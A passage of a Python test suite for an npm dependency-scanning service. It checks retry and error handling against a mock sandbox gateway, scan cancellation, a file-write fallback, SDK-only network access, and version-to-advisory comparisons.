    gw = MockB3IQGateway()
    gw.sandbox_create_failures = [
        _problem("node_unavailable", "no capacity on worker"),
        _problem("node_unavailable", "rebalancing"),
    ]
    # The app builds its own client here. Inside the service the SDK reads where the API is from the environment,
    # under the B3OS_ name too, and sends no key to it.
    for name in ("B3IQ_API_URL", "B3IQ_API_KEY"):
        monkeypatch.delenv(name, raising=False)
    monkeypatch.setenv("B3OS_API_URL", gw.base_url)
    monkeypatch.setenv("B3OS_API_KEY", "b3os_fallback_secret")
    try:
        app = create_app(Settings(data_dir=tmp_path / "recover", demo_mode=False))
        with TestClient(app) as client:
            resp = client.post(
                "/api/scans",
                json={
                    "ecosystem": "npm",
                    "manifest_text": json.dumps({"name": "retry-ok", "dependencies": {"lodash": "4.17.15"}}),
                    "deep_sandbox_audit": True,
                },
            )
            scan = _wait_for_scan(client, resp.json()["id"])
            assert scan["status"] == "completed"
            assert scan["sandbox_audit"]["status"] == "completed"
            assert scan["sandbox_audit"]["deleted"] is True
            sbx_calls = [c for c in gw.calls if c["path"] == "/v1/sandboxes"]
            assert len(sbx_calls) == 3
            assert all(c["auth"] is None for c in sbx_calls)
    finally:
        gw.close()

    # Verify exhausted 429 concurrency_limited surfaces clear human-readable message after 4 attempts
    gw2 = MockB3IQGateway()
    gw2.sandbox_create_failures = [_problem("concurrency_limited", "max 2 concurrent sandboxes")] * 4
    try:
        app2 = _live_app(Settings(data_dir=tmp_path / "exhaust", demo_mode=False), gw2)
        with TestClient(app2) as client2:
            resp2 = client2.post(
                "/api/scans",
                json={
                    "ecosystem": "npm",
                    "manifest_text": json.dumps({"name": "retry-429", "dependencies": {"lodash": "4.17.15"}}),
                    "deep_sandbox_audit": True,
                },
            )
            scan2 = _wait_for_scan(client2, resp2.json()["id"])
            assert scan2["status"] == "completed"
            assert scan2["sandbox_audit"]["status"] == "error"
            assert scan2["sandbox_audit"]["sandbox_id"] is None
            assert scan2["sandbox_audit"]["deleted"] is False
            assert "concurrency limit" in scan2["sandbox_audit"]["error"].lower()
            sbx_calls2 = [c for c in gw2.calls if c["path"] == "/v1/sandboxes"]
            assert len(sbx_calls2) == 4
    finally:
        gw2.close()


def test_pack_not_found_404_surfaces_as_gateway_error_and_does_not_retry(tmp_path: Path) -> None:
    gw = MockB3IQGateway()
    gw.fail_actions_404_code = "pack_not_found"
    try:
        app = _live_app(Settings(data_dir=tmp_path, demo_mode=False), gw)
        with TestClient(app) as client:
            resp = client.post(
                "/api/scans",
                json={
                    "ecosystem": "npm",
                    "manifest_text": json.dumps({"name": "missing-pack", "dependencies": {"lodash": "4.17.15"}}),
                    "deep_sandbox_audit": False,
                },
            )
            scan = _wait_for_scan(client, resp.json()["id"])
            assert scan["status"] == "failed"
            assert "pack_not_found" in (scan["error_message"] or "")
            # 404 must NOT be retried!
            action_calls = [c for c in gw.calls if c["path"] == "/v1/actions/call"]
            assert len(action_calls) == 1
    finally:
        gw.close()


def test_delete_active_scan_cancels_cleanly_without_fk_error(tmp_path: Path) -> None:
    gw = MockB3IQGateway()
    gw.action_delay_s = 0.2
    try:
        app = _live_app(Settings(data_dir=tmp_path, demo_mode=False), gw)
        with TestClient(app) as client:
            resp = client.post(
                "/api/scans",
                json={
                    "ecosystem": "npm",
                    "manifest_text": json.dumps({"name": "cancel-me", "dependencies": {"lodash": "4.17.15"}}),
                    "deep_sandbox_audit": False,
                },
            )
            scan_id = resp.json()["id"]
            del_resp = client.delete(f"/api/scans/{scan_id}")
            assert del_resp.status_code == 200
            assert del_resp.json()["deleted"] is True
            assert client.get(f"/api/scans/{scan_id}").status_code == 404
    finally:
        gw.close()


def test_write_sandbox_file_falls_back_to_exec_on_503(tmp_path: Path) -> None:
    target = tmp_path / "inspector.py"
    payload = "print('hello sentinel')\n" * 800  # >18 KiB
    calls: list[tuple[str, str]] = []

    def handler(request: httpx.Request) -> httpx.Response:
        call = (request.method, request.url.path)
        calls.append(call)
        if call == ("PUT", "/v1/sandboxes/sbx_test/files"):
            assert request.url.params["path"] == str(target)
            return _problem_response(_problem("node_unavailable", "Node n1 is not reachable"))
        if call == ("POST", "/v1/sandboxes/sbx_test/exec"):
            # Run the command the client sent, as the sandbox would.
            proc = subprocess.run(json.loads(request.content)["cmd"], capture_output=True, text=True, check=False)
            return httpx.Response(
                200,
                json={
                    "object": "exec_result",
                    "exit_code": proc.returncode,
                    "signal": None,
                    "timed_out": False,
                    "stdout": proc.stdout,
                    "stderr": proc.stderr,
                    "stdout_truncated": False,
                    "stderr_truncated": False,
                    "duration_ms": 1.0,
                },
            )
        return _problem_response(_problem("route_not_found", f"Unexpected call {request.method} {request.url.path}"))

    async def _run() -> None:
        client = _client(Settings(data_dir=tmp_path), handler)
        try:
            await client.write_sandbox_file("sbx_test", str(target), payload)
        finally:
            await client.close()
        assert calls[0] == ("PUT", "/v1/sandboxes/sbx_test/files")
        assert calls.count(("POST", "/v1/sandboxes/sbx_test/exec")) >= 2
        assert target.read_text(encoding="utf-8") == payload

    asyncio.run(_run())


def test_the_app_reaches_b3iq_only_through_the_sdk() -> None:
    for module in sorted((ROOT / "app").glob("*.py")):
        code = module.read_text(encoding="utf-8")
        for library in ("httpx", "requests", "aiohttp", "urllib.request"):
            assert not re.search(rf"^\s*(import|from) {re.escape(library)}\b", code, re.M), (
                f"app/{module.name} imports {library}: call B3IQ through the b3iq SDK"
            )


def test_exact_npm_comparison_reads_metadata_only_and_survives_restart(tmp_path: Path) -> None:
    gw = MockB3IQGateway()
    try:
        cfg = Settings(data_dir=tmp_path)
        with TestClient(_live_app(cfg, gw)) as client:
            examples = client.get("/api/presets").json()["comparison_examples"]
            assert [ex["input"]["spec"] for ex in examples] == [
                "lodash@4.17.15", "axios@0.21.1", "request@2.88.2",
            ]
            assert all(ex["output"]["demo_mode"] and "created_at" not in ex for ex in examples)
            assert len(examples[0]["output"]["changes"]["only_requested"]) == 2
            assert examples[-1]["output"]["requested"]["deprecated"]
            assert client.get("/api/npm-comparisons").json()["runs"] == []
            assert not gw.calls
            for bad in ["lodash", "lodash@latest", "lodash@^4.0.0", "../name@2.0.0", "name@1.2.3 || 2.0.0"]:
                assert client.post("/api/npm-comparisons", json={"spec": bad}).status_code == 422
            assert not gw.calls
            result = client.post("/api/npm-comparisons", json={"spec": "lodash@4.17.15"})
            assert result.status_code == 200
            run = result.json()["run"]
            output = run["output"]
            assert output["requested"]["version"] == "4.17.15"
            assert output["latest"]["version"] == "4.17.21"
            assert output["changes"] == {"only_requested": ["GHSA-p6mc-m468-83gw"], "both": [], "only_latest": []}
            assert len(gw.calls) == 3
            assert all(c["path"] == "/v1/actions/call" for c in gw.calls)
            assert {c["body"]["ref"] for c in gw.calls} == {
                "io.b3os/deps-dev/get-package@1", "io.b3os/deps-dev/get-version@1"
            }
            same = client.post("/api/npm-comparisons", json={"spec": "lodash@4.17.21"}).json()["run"]
            assert len(gw.calls) == 5
            assert same["output"]["latest"] == same["output"]["requested"]
            assert client.post("/api/npm-comparisons", json={"spec": "missing@1.0.0"}).status_code == 404
            assert "cron:" not in client.get("/api/routines/watch-deps").json()["definition"]

        with TestClient(_live_app(cfg, gw)) as client:
            assert client.get("/api/npm-comparisons").json()["runs"] == [same, run]
            assert not client.get("/api/routines/watch-deps").json()["runs"]
            assert len(gw.calls) == 6
    finally:
        gw.close()


def test_npm_comparison_does_not_infer_missing_or_mismatched_evidence(tmp_path: Path) -> None:
    from types import SimpleNamespace

    requested = {"name": "@org/ui", "version": "1.1.1-beta.2", "advisories": ["A", "A", "B"]}

    async def package(system: str, name: str, limit: int) -> SimpleNamespace:
        assert system == "npm" and name == "@org/ui"
        return SimpleNamespace(output={"default_version": "2.0.0"})

    async def release(system: str, name: str, version: str) -> SimpleNamespace:
        if version == "2.0.0":
            return SimpleNamespace(output={"name": name, "version": version, "advisories": ["B", "C"]})
        return SimpleNamespace(output=requested)

    with TestClient(create_app(Settings(data_dir=tmp_path))) as client:
        client.app.state.b3iq.deps_get_package = package
        client.app.state.b3iq.deps_get_version = release
        pin = {"spec": "@org/ui@1.1.1-beta.2"}
        data = client.post("/api/npm-comparisons", json=pin).json()["run"]["output"]
        assert data["changes"] == {"only_requested": ["A"], "both": ["B"], "only_latest": ["C"]}
        del requested["advisories"]
        partial = client.post("/api/npm-comparisons", json=pin).json()["run"]
        assert partial["status"] == "partial" and partial["output"]["changes"] is None
        assert partial["output"]["requested"]["advisories"] is None
        requested["version"] = "2.0.0"
        assert client.post("/api/npm-comparisons", json=pin).status_code == 502
        assert len(client.get("/api/npm-comparisons").json()["runs"]) == 2


def test_compare_demo_only_returns_known_pins(tmp_path: Path) -> None:
    with TestClient(create_app(Settings(data_dir=tmp_path, demo_mode=True))) as client:
        assert client.post("/api/npm-comparisons", json={"spec": "lodash@4.0.0"}).status_code == 422
        demo = client.post("/api/npm-comparisons", json={"spec": "lodash@4.17.15"}).json()["run"]["output"]
        assert demo["demo_mode"] and len(demo["changes"]["only_requested"]) == 2


def test_advisory_names_are_optional_bounded_and_persisted(tmp_path: Path) -> None:
    gw = MockB3IQGateway()
    try:
        with TestClient(_live_app(Settings(data_dir=tmp_path), gw)) as client:
            spec = {"spec": "lodash@4.17.15"}
            assert not client.post("/api/npm-comparisons", json=spec).json()["run"]["output"]["advisory_titles"]
            run = client.post("/api/npm-comparisons", json={**spec, "include_titles": True}).json()["run"]
            assert run["output"]["advisory_titles"] == {"GHSA-p6mc-m468-83gw": "Prototype Pollution in lodash"}
            assert len(gw.calls) == 7
            assert client.get("/api/npm-comparisons").json()["runs"][0] == run
            sample = client.get("/api/presets").json()["comparison_examples"][0]
            assert len(sample["output"]["advisory_titles"]) == 2
            assert len(gw.calls) == 7
    finally:
        gw.close()
